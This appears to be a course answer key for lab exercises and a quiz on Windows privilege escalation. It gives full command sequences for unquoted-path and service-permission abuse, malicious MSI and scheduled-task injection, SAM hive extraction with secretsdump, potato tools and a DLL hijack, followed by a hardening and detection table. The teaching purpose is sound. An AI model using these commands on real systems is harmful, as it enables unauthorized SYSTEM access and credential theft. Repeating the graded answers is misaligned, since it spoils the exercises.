# Answers: Windows Privilege Escalation — worked solutions and quiz

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 13 · Level 200 (OSCP)

Worked solutions for every lab exercise, then a self-check quiz. Commands assume you are the `student`
foothold user on the victim `192.168.56.20`, with Kali at `192.168.56.10` serving `\\192.168.56.10\share`.
Output is illustrative — your flag string, SIDs and hashes will match your VM, not the samples here.
The protected flag planted by `setup.ps1` is:

```
PRIVESC-SYSTEM-FLAG-3f2a9c71d5e84b06af18c2d4e6b7a901
```

## Exercise 1 — Enumerate and triage

**Step 1: who am I, and what can I do?**

```cmd
whoami /all
```

Read three things from the output: your **groups** (`BUILTIN\Users`, `Everyone`,
`Authenticated Users` — *not* Administrators), your **integrity level** (Medium), and the **PRIVILEGES**
table. On this lab, as an interactive `student` you hold the ordinary user set; the escalation-relevant
privileges (`SeImpersonatePrivilege` etc.) appear when your foothold is a *service* account — the lab's
Exercise 5 note explains how to reproduce that context. Record whichever privileges are present.

**Step 2: what runs privileged, and what can I write?**

```cmd
:: unquoted service paths with spaces (ignore the quoted/System32 ones)
wmic service get Name,PathName,StartMode | findstr /i /v "\"" | findstr /i " "
:: -> VulnUpdater : C:\Program Files\Vuln Updater\updater service\update.exe   (unquoted, spaces)

:: services this user can modify / start / stop
accesschk.exe /accepteula -uwcqv student *
:: -> HealthMonitor : SERVICE_CHANGE_CONFIG, SERVICE_START, SERVICE_STOP
:: -> VulnUpdater   : SERVICE_START, SERVICE_STOP

:: writable intermediate directory for the unquoted path
accesschk.exe /accepteula -dqv "C:\Program Files\Vuln Updater"
:: -> RW student  (M)

:: scheduled tasks and their run-as account
schtasks /query /fo LIST /v | findstr /i "TaskName Run_As Task_To_Run"
:: -> SysMaintenance  Run As User: SYSTEM   Task To Run: ...\maintenance.ps1
:: -> ReportGen       Run As User: SYSTEM   Task To Run: C:\ReportTool\reporter.exe

:: AlwaysInstallElevated, both hives
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
:: -> both 0x1

:: credentials lying around
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
dir /b C:\Backups          :: SAM, SYSTEM  (readable)
dir /b C:\Windows\Panther  :: Unattend.xml
```

**Step 3: winPEAS, then reconcile.** Stage and run it, teeing to a file:

```cmd
copy \\192.168.56.10\share\winPEASx64.exe C:\Users\Public\
C:\Users\Public\winPEASx64.exe > C:\Users\Public\winpeas.txt
```

winPEAS highlights the same leads in RED/YELLOW. The triage discipline: **every red line gets a manual
confirmation** (`sc qc`, `accesschk`, `icacls`) before you trust it, because winPEAS both over- and
under-reports.

**Confirm you are denied the objective:**

```cmd
type C:\PrivEsc\flag.txt
:: Access is denied.
```

**Success:** ranked lead list — (1) weak service perms `HealthMonitor` (fastest), (2) unquoted path
`VulnUpdater`, (3) writable scheduled-task script `SysMaintenance`, (4) `AlwaysInstallElevated`,
(5) readable SAM/SYSTEM + autologon creds, (6) DLL hijack `ReportGen`/`C:\ReportTool`.

## Exercise 2 — Unquoted service path → SYSTEM

Confirm, build a **service-safe** payload (a plain reverse shell exits and the SCM reports failure — use
`exe-service` or an inert marker), plant at the interception point, restart.

```cmd
sc qc VulnUpdater
:: BINARY_PATH_NAME : C:\Program Files\Vuln Updater\updater service\update.exe   (no quotes)
```

The search order makes `C:\Program Files\Vuln Updater\updater.exe` the useful interception file (the
directory `C:\Program Files\Vuln Updater` is writable by `student`). Build an inert service payload:

```bash
# Kali: a service-safe marker/escalation (adds student to admins and signals the SCM cleanly)
msfvenom -p windows/x64/exec CMD='net localgroup administrators student /add' -f exe-service -o updater.exe
cp updater.exe ~/m13/share/
```

```cmd
copy \\192.168.56.10\share\updater.exe "C:\Program Files\Vuln Updater\updater.exe"
sc stop VulnUpdater & sc start VulnUpdater
:: SCM resolves ...\Vuln Updater\updater.exe BEFORE the real ...\updater service\update.exe
net localgroup administrators     :: student now present -> open an elevated shell and:
type C:\PrivEsc\flag.txt
:: PRIVESC-SYSTEM-FLAG-3f2a9c71d5e84b06af18c2d4e6b7a901
```

**Why it worked:** both preconditions held — a **writable earlier candidate** path and the **right to
restart** (the service DACL grants Users start/stop). If you lacked restart rights on a `demand` service
you would set it to auto-start and reboot.

**Vulnerable service: `VulnUpdater`.**

**Dead ends worth knowing:** a `windows/x64/shell_reverse_tcp` dropped here often "fails" in the SCM even
though your `nc` listener caught the shell for a second — the service control manager kills it when it
doesn't respond as a service. Use `exe-service`, or just a `cmd /c` command via the weak-perms route.

## Exercise 3 — Weak service permissions → SYSTEM

No file write at all — you rewrite the configuration:

```cmd
accesschk.exe /accepteula -uwcqv student HealthMonitor
:: SERVICE_CHANGE_CONFIG  SERVICE_START  SERVICE_STOP

sc config HealthMonitor binPath= "C:\Windows\System32\cmd.exe /c net localgroup administrators student /add"
sc stop HealthMonitor & sc start HealthMonitor
:: the service start launches your cmd as LocalSystem; the start "fails" (cmd is not a service) but the
:: command already ran.
net localgroup administrators     :: student present -> elevate -> read flag
```

(Equally: `binPath= "C:\Windows\System32\cmd.exe /c whoami > C:\Users\Public\proof_svcperm.txt"`.)

**Difference from Exercise 2:** Exercise 2 abuses how the SCM *resolves* a path (you plant a file at an
earlier candidate); Exercise 3 abuses the service's **DACL** (`SERVICE_CHANGE_CONFIG`) to change *what*
the path is — no planting, no restart-of-a-fixed-binary needed. Restore the original binPath
(`C:\HealthMonitor\monitor.exe`) if you want the service healthy again.

**Vulnerable service: `HealthMonitor`.**

## Exercise 4 — AlwaysInstallElevated and a writable scheduled task

**Path A — AlwaysInstallElevated MSI:**

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
:: both 0x1
```

```bash
# Kali
msfvenom -p windows/x64/exec CMD='net localgroup administrators student /add' -f msi -o evil.msi
cp evil.msi ~/m13/share/
```

```cmd
copy \\192.168.56.10\share\evil.msi C:\Users\Public\evil.msi
msiexec /quiet /qn /i C:\Users\Public\evil.msi
net localgroup administrators     :: student present (installer ran as SYSTEM)
```

**Why both hives:** the Windows Installer only elevates when `AlwaysInstallElevated` is `1` in **both**
`HKLM` and `HKCU`. If only one is set the MSI runs with the caller's (your low) privileges — a frequent
reason this "doesn't work" for people who checked only HKLM.

**Path B — writable scheduled-task script:**

```cmd
schtasks /query /tn SysMaintenance /fo LIST /v   :: Run As User: SYSTEM ; -f C:\Scripts\maintenance.ps1
accesschk.exe /accepteula -quv "C:\Scripts\maintenance.ps1"   :: student has M (write)
powershell -c "Add-Content C:\Scripts\maintenance.ps1 '\"ran as $(whoami)\" | Out-File C:\Users\Public\proof_task.txt; net localgroup administrators student /add'"
:: wait up to 60s for the next minute-schedule fire
type C:\Users\Public\proof_task.txt     :: nt authority\system
```

**Success:** both markers present; `student` in Administrators; flag readable via either path.

## Exercise 5 — Credential harvesting and token-privilege analysis

**(a) Registry autologon + answer file:**

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
:: DefaultUserName  REG_SZ  svc_backup
:: DefaultPassword  REG_SZ  Backup#2026Winter!
type C:\Windows\Panther\Unattend.xml      :: <Value>QWRtaW5MYWIyMDI2</Value> -> base64 "AdminLab2026"
```

```bash
echo 'QWRtaW5MYWIyMDI2' | base64 -d ; echo    # -> AdminLab2026
```

**(b) Offline SAM/SYSTEM → NT hashes:**

```cmd
copy C:\Backups\SAM    \\192.168.56.10\share\SAM
copy C:\Backups\SYSTEM \\192.168.56.10\share\SYSTEM
```

```bash
cd ~/m13/share
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
# [*] Target system bootKey: 0x....
# [*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:<32-hex NT hash>:::
# labadmin:1001:aad3b435b51404eeaad3b435b51404ee:<32-hex NT hash>:::
# svc_backup:1002:aad3b435...:<NT hash>:::
```

The **`labadmin` NT hash** is the deliverable; it feeds pass-the-hash and the AD modules. You did not need
to defeat the live SAM ACL — the misconfiguration was a *readable backup* of the hives.

**(c) Token privilege / potato analysis:** the escalation primitive is **`SeImpersonatePrivilege`** —
held by service accounts (`LOCAL SERVICE`, `NETWORK SERVICE`, IIS app-pool, many SQL contexts). The
potato family abuses it: coerce a SYSTEM service to authenticate to a listener you control, use
`SeImpersonate` to impersonate that incoming SYSTEM token, then spawn a process under it. To reproduce a
service-account foothold on the VM, run a shell through a context that holds the privilege (e.g. a PsExec
`-s`-style service, or an IIS app pool if you install one) and check:

```cmd
whoami /priv | findstr /i impersonate
:: SeImpersonatePrivilege   Enabled
```

Then attempt, in order, and record the result:

```cmd
PrintSpoofer64.exe -i -c cmd         :: Spooler named-pipe coercion
GodPotato -cmd "cmd /c whoami > C:\Users\Public\proof_potato.txt"   :: DCOM activation
```

**Honest expected result:** on a fully patched Win10 22H2 some potato vectors are closed; GodPotato has
the broadest coverage. If one fires, `proof_potato.txt` reads `nt authority\system`. If none fire on your
build, that is a legitimate finding — document the privilege, the mechanism, and the tools attempted. The
guaranteed, graded outcomes are the autologon password, the `labadmin` NT hash, and the privilege
explanation.

## Exercise 6 — Capstone: DLL hijack → SYSTEM, then the defender switch

**Find the missing load** (confirming the setup): with Procmon on the victim, filter
`Process Name is reporter.exe`, `Result is NAME NOT FOUND`, path ends `.dll` → `reporter.exe` searches
`C:\ReportTool\hijackme.dll` and does not find it (`C:\ReportTool` is writable by `student`).

**Build on Kali** (the vulnerable host + the malicious DLL are in `lab/vuln-src/`):

```bash
cd lab/vuln-src
x86_64-w64-mingw32-gcc -o reporter.exe reporter.c      # the SYSTEM-run host
x86_64-w64-mingw32-gcc -shared -o hijackme.dll hijack.c # inert marker DLL (DllMain payload)
cp reporter.exe hijackme.dll ~/m13/share/
```

**Stage and plant on the victim:**

```cmd
copy \\192.168.56.10\share\reporter.exe  C:\ReportTool\reporter.exe
copy \\192.168.56.10\share\hijackme.dll  C:\ReportTool\hijackme.dll
:: the ReportGen task runs C:\ReportTool\reporter.exe as SYSTEM every 2 min;
:: reporter.exe LoadLibrary("hijackme.dll") finds YOUR dll in its own (writable) dir first.
type C:\Users\Public\proof_dll.txt      :: DLL-HIJACK ran as ... nt authority\system
type C:\PrivEsc\flag.txt                :: PRIVESC-SYSTEM-FLAG-3f2a9c71d5e84b06af18c2d4e6b7a901
```

**Why it worked:** `reporter.c` loads the DLL **by name**, so Windows checks the application's own
directory first; that directory is writable, so your DLL wins with no competition (a "missing DLL"
hijack). Because the task runs the host as SYSTEM, `DllMain` executes as SYSTEM.

**The defender switch — hardening + detection table** (the required deliverable):

| Misconfig (exercise) | Fix | Detection signal |
|---|---|---|
| Unquoted service path `VulnUpdater` (Ex2) | Quote the `ImagePath`; remove non-admin write on service dirs | Audit: `Get-CimInstance Win32_Service \| ? PathName -notmatch '^"' \| ? PathName -match ' '`; Event **7045/4697**, Sysmon **13** |
| Weak service perms `HealthMonitor` (Ex3) | Strip `SERVICE_CHANGE_CONFIG` from Users; tighten DACL | `accesschk -uwcqv "Authenticated Users" *`; service-config change events |
| AlwaysInstallElevated (Ex4) | Set both hives to `0`/absent via GPO (*Disabled*) | Query both reg values fleet-wide; Sysmon **1** `msiexec`→`cmd/powershell` |
| Writable task script `SysMaintenance` (Ex4) | Store task scripts in admin-only dirs; run as least privilege | Event **4698/4702**; Sysmon **11** on the script; SYSTEM child of `taskeng` |
| Autologon/answer-file/hive creds (Ex5) | Remove `DefaultPassword`/use LAPS; scrub `unattend.xml`; restrict hive backups | Non-SYSTEM reads of Winlogon key / `C:\...\config\SAM`; Sysmon **1** on `reg save` |
| `SeImpersonate` (Ex5) | Remove the privilege from accounts that don't need it; patch; disable unused Spooler | Service/app-pool account spawning `cmd/powershell` (Sysmon **1**); **4624** type 9 |
| DLL hijack `ReportTool` (Ex6) | Make app/search-path dirs non-writable; fully qualified `LoadLibrary`; ship all DLLs | Sysmon **7** DLL load from user-writable path |

**Success:** `proof_dll.txt` shows SYSTEM, flag read via the DLL path, and the table above completed in
`privesc.md`.

## Self-check quiz

1. Why is reaching `NT AUTHORITY\SYSTEM` the goal of local escalation rather than "Administrator", and
   why can membership in the Administrators group still leave you unable to act as admin?
2. For an unquoted service path `C:\Program Files\App One\svc bin\run.exe`, list the candidate paths the
   SCM tries in order, and state the **two** conditions you need to exploit it.
3. What single service-DACL right lets you escalate without writing any file, and what one command uses
   it?
4. `AlwaysInstallElevated` is set to `1` in `HKLM` only. Will `msiexec /i evil.msi` run as SYSTEM for a
   standard user? Why or why not?
5. You have a readable copy of the `SAM` and `SYSTEM` hives but are not an administrator. Which tool and
   mode recovers the local NT hashes, and why don't you need to defeat the live `SAM` file's ACL?
6. Which privilege underpins the "potato" family, which accounts typically hold it, and in one sentence
   what does a potato actually do with it?
7. Why does a plain `windows/x64/shell_reverse_tcp` payload often "fail" when used as a service binary,
   and what payload format fixes it?
8. In a DLL hijack, what is the difference between a *missing-DLL* hijack and a *search-order* hijack, and
   which directory in the default search order is the attacker's best plant location?
9. Give the one-line fix and one detection signal for a writable scheduled-task script that runs as
   SYSTEM.
10. You run winPEAS and it flags ten "vulnerabilities" in red. What is your next step before building any
    payload, and why?

### Answers

1. **SYSTEM** is the local machine's most powerful practical account (services run as it; it owns the
   box), whereas "Administrator" is just one user. Being *in* the Administrators group is not the same as
   being *elevated*: UAC hands admins a **filtered, Medium-integrity token** for ordinary work, so you
   must cross the UAC boundary to use admin rights — which is why going straight to SYSTEM via a
   service/task/MSI is cleaner.
2. Order: `C:\Program.exe` → `C:\Program Files\App.exe` → `C:\Program Files\App One\svc.exe` →
   `C:\Program Files\App One\svc bin\run.exe`. Conditions: **(1)** write access to an earlier candidate
   path (a writable intermediate directory), and **(2)** the ability to **restart** the service (start/stop
   rights, or reboot for an auto-start service).
3. **`SERVICE_CHANGE_CONFIG`** (shown as `DC` in SDDL). Command:
   `sc config <svc> binPath= "C:\Windows\System32\cmd.exe /c <command>"`, then stop/start the service.
4. **No.** The Windows Installer elevates only when `AlwaysInstallElevated` is `1` in **both** `HKLM` and
   `HKCU`. With only `HKLM` set, the MSI runs with the caller's (low) privileges.
5. **`impacket-secretsdump -sam SAM -system SYSTEM LOCAL`**. It parses the hive files *offline*, so the
   live `SAM`'s SYSTEM-only ACL is irrelevant — the misconfiguration was leaving a **readable backup** of
   the hives, not weakening the live file.
6. **`SeImpersonatePrivilege`**. Held by service accounts — `LOCAL SERVICE`, `NETWORK SERVICE`, IIS
   app-pool identities, many SQL/service contexts. A potato coerces a SYSTEM service to authenticate to a
   listener the attacker controls, then uses `SeImpersonate` to impersonate that SYSTEM token and spawn a
   process under it.
7. The **SCM expects a service binary** that signals the service control manager within ~30 s; a plain
   reverse shell neither signals nor stays, so the SCM kills it and reports failure (sometimes after your
   listener briefly caught it). Fix: build with **`-f exe-service`**, or use a one-shot
   `cmd /c <command>` binPath.
8. A **missing-DLL** hijack: the program requests a DLL that exists nowhere in the search path, so your
   DLL in a writable searched directory loads uncontested. A **search-order** hijack: the real DLL exists
   but you place yours in a directory searched *earlier* that you can write to. Best plant location:
   **the application's own directory** (searched first in safe DLL search mode).
9. **Fix:** store the task's script/binary in an admin-only directory (and run the task as the
   least-privileged account that works, not SYSTEM). **Detection:** Security Event **4698** (task
   created) / **4702** (updated), or Sysmon **Event 11** on the target script, or a SYSTEM-context child
   process of `taskeng`/`svchost`.
10. **Manually confirm each lead** (`sc qc`, `accesschk`, `icacls`, `reg query`) before weaponising it.
    winPEAS both over-reports (flags harmless defaults) and under-reports (misses non-default setups);
    building a payload against an unconfirmed "red line" wastes the restart/attempt and can tip off
    defenders for nothing.
